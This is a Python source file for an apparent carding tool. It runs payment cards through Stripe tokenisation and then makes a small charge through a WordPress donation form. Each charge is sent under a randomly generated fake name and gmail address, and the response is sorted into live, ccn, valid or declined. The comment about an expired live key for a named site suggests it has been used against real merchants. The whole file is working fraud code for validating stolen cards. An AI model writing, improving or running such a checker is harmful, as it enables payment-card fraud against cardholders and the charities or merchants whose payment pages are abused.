import os
import random
import string
import time
from typing import Any

from ubb.func import http

UA = (
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_5 like Mac OS X) "
    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.4 Mobile/15E148 Safari/604.1"
)


def _gateway() -> dict[str, str]:
    key = os.getenv("STRIPE_PUBLISHABLE_KEY", "").strip()
    url = os.getenv("STRIPE_CHARGE_URL", "").strip()
    if not key or not url:
        raise ValueError(
            "Set STRIPE_PUBLISHABLE_KEY and STRIPE_CHARGE_URL. "
            "The legacy breslov pk_live key in source is expired (api_key_expired)."
        )
    return {"publishable_key": key, "charge_url": url}


def _identity() -> dict[str, str]:
    letters = string.ascii_lowercase
    first = "".join(random.choice(letters) for _ in range(6))
    last = "".join(random.choice(letters) for _ in range(6))
    return {"name": f"{first}+{last}", "email": f"{first}.{last}@gmail.com"}


def _classify(text: str) -> str:
    lowered = text.lower()
    if "security code is" in lowered or "security code" in lowered:
        return "ccn"
    if "true" in lowered or "payment successful" in lowered:
        return "live"
    if "declined" in lowered:
        return "declined"
    if "purchase" in lowered or "funds" in lowered:
        return "valid"
    return "declined"


def _stripe_api_error(payload: dict, fallback: str) -> str:
    if not isinstance(payload, dict):
        return fallback
    err = payload.get("error")
    if isinstance(err, dict):
        parts = [err.get("message"), err.get("code")]
        text = ": ".join(p for p in parts if p)
        if text:
            return text
    return fallback


async def check_card(number: str, month: str, year: str, cvc: str, amount: int = 1) -> dict[str, Any]:
    started = time.perf_counter()
    gateway = _gateway()
    identity = _identity()

    fingerprint = await http.post(
        "https://m.stripe.com/6",
        pdata={},
        headers={
            "user-agent": UA,
            "accept": "application/json, text/plain, */*",
            "content-type": "application/x-www-form-urlencoded",
        },
    )
    fp_body = fingerprint.json()
    if not isinstance(fp_body, dict):
        raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    for key in ("guid", "muid", "sid"):
        if key not in fp_body:
            raise ValueError(f"Stripe fingerprint failed: {fingerprint.text[:200]}")
    guid, muid, sid = fp_body["guid"], fp_body["muid"], fp_body["sid"]

    token_payload = {
        "guid": guid,
        "muid": muid,
        "sid": sid,
        "key": gateway["publishable_key"],
        "card[name]": identity["name"],
        "card[number]": number,
        "card[exp_month]": month,
        "card[exp_year]": year,
        "card[cvc]": cvc,
    }
    token_res = await http.post(
        "https://api.stripe.com/v1/tokens",
        pdata=token_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded",
            "accept": "application/json",
            "origin": "https://js.stripe.com",
            "referer": "https://js.stripe.com/",
        },
    )
    token_body = token_res.json()
    if not isinstance(token_body, dict):
        raise ValueError(f"Stripe token: {token_res.text[:300]}")
    if "id" not in token_body:
        raise ValueError(f"Stripe token: {_stripe_api_error(token_body, token_res.text[:300])}")

    token_id = token_body["id"]
    card = token_body.get("card") or {}
    if not isinstance(card, dict):
        card = {}

    charge_payload = {
        "action": "wp_full_stripe_payment_charge",
        "formName": "Donate",
        "fullstripe_name": identity["name"],
        "fullstripe_email": identity["email"],
        "fullstripe_custom_amount": amount,
        "stripeToken": token_id,
    }
    charge_res = await http.post(
        gateway["charge_url"],
        pdata=charge_payload,
        headers={
            "user-agent": UA,
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "accept": "application/json, text/javascript, */*; q=0.01",
        },
        cookies={"stripe_mid": muid, "stripe_sid": sid},
    )
    try:
        charge_json = charge_res.json()
        if isinstance(charge_json, dict):
            message = charge_json.get("msg", charge_res.text)
        elif charge_json is not None:
            message = f"{charge_json}"
        else:
            message = charge_res.text[:500]
    except ValueError:
        message = charge_res.text[:500]

    if charge_res.status_code >= 400:
        message = f"HTTP {charge_res.status_code}: {message}"[:500]

    return {
        "outcome": _classify(charge_res.text),
        "message": message,
        "brand": card.get("brand"),
        "country": card.get("country"),
        "elapsed": round(time.perf_counter() - started, 2),
    }